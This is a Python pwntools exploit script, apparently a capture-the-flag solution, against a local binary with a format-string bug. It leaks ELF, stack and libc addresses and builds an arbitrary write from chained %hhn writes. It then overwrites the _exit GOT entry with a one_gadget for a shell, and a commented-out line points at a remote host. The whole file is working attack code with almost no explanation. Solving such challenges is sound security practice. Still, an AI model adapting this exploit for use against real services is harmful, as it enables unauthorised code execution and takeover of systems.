#!/usr/bin/env python3
from pwn import *

bin = "./pwn"
elf = ELF(bin)
libc = ELF("./libc.so.6")

while True:
    p = process(bin)
    # p = gdb.debug(bin)
    # p = remote("1.95.188.222", 8889)

    # get the elf base
    p.sendafter(b"Please input: \n", "%p")
    bss_start = int(p.recv(14).strip(), 16)
    elf_base = bss_start - 0x4020
    log.info("elf base: " + hex(elf_base))

    # get the stack address
    buffer_shadow = elf_base + 0x4030
    p.sendafter(b"Please input: \n", f"%5$saaaa".encode() + p64(buffer_shadow))
    stack_buf = u64(p.recv(6).ljust(8, b"\x00"))    
    log.info("stack addr: " + hex(stack_buf))

    # get the libc base
    snprintf_got = elf_base + 0x4010
    p.sendafter(b"Please input: \n", f"%5$saaaa".encode() + p64(snprintf_got))
    snprintf_leak = u64(p.recv(6).ljust(8, b"\x00"))
    libc_base = snprintf_leak - libc.symbols['snprintf']
    log.info("libc base: " + hex(libc_base))
    
    # check suitable stack addr
    lower = (stack_buf + 0x40) & 0xffff
    upper = (stack_buf + 0x180) & 0xffff
    second_ptr = (stack_buf & 0xffffffffffff0000) + 0x10000
    if upper < lower:
        second_index = 4 + (((second_ptr - stack_buf) & 0xffff) // 8)
        p.sendafter(b"Please input: \n", f"%{second_index}$p".encode())
        stack_check = int(p.recv(14).strip(), 16)
        if stack_check > stack_buf:
            log.info("found suitable stack addr!")
            break
    p.close()

# calculate ptr_address and indices
first_ptr = second_ptr - 0x8
first_index = second_index - 1
p.sendafter(b"Please input: \n", b"%5$hn".ljust(8, b"\x00") + p64(first_ptr))
p.sendafter(b"Please input: \n", f"%{first_index}$hhn".encode())
third_ptr = stack_check & 0xffffffffffffff00
third_index = 4 + (((third_ptr - stack_buf) & 0xffff) // 8)

def arb_write(addr, value):
    # use two ptrs to construct arbitrary address
    addr = int.to_bytes(addr, 8, 'little')
    for i in range(8):
        payload = ("" if i == 0 else f"%{i}c") + f"%{first_index}$hhn"
        p.sendafter(b"Please input: \n", payload.encode())
        payload = ("" if addr[i] == 0 else f"%{addr[i]}c") + f"%{second_index}$hhn"
        p.sendafter(b"Please input: \n", payload.encode())
    # reset the last byte of second ptr to 0
    p.sendafter(b"Please input: \n", f"%{first_index}$hhn".encode())
    # construct value pointed by the third ptr
    value = int.to_bytes(value, value.bit_length() // 8 + 1, 'little')
    for i in range(len(value)):
        payload = ("" if i == 0 else f"%{i}c") + f"%{second_index}$hhn"
        p.sendafter(b"Please input: \n", payload.encode())
        payload = ("" if value[i] == 0 else f"%{value[i]}c") + f"%{third_index}$hhn"
        p.sendafter(b"Please input: \n", payload.encode())

# change _exit GOT entry to onegadget
arb_write(elf_base + elf.got['_exit'], libc_base + 0xebc81) 

# exit
p.sendafter(b"Please input: \n", b"%5$n".ljust(8, b"\x00") + p64(elf_base + elf.symbols['buffer_shadow']))

p.interactive()
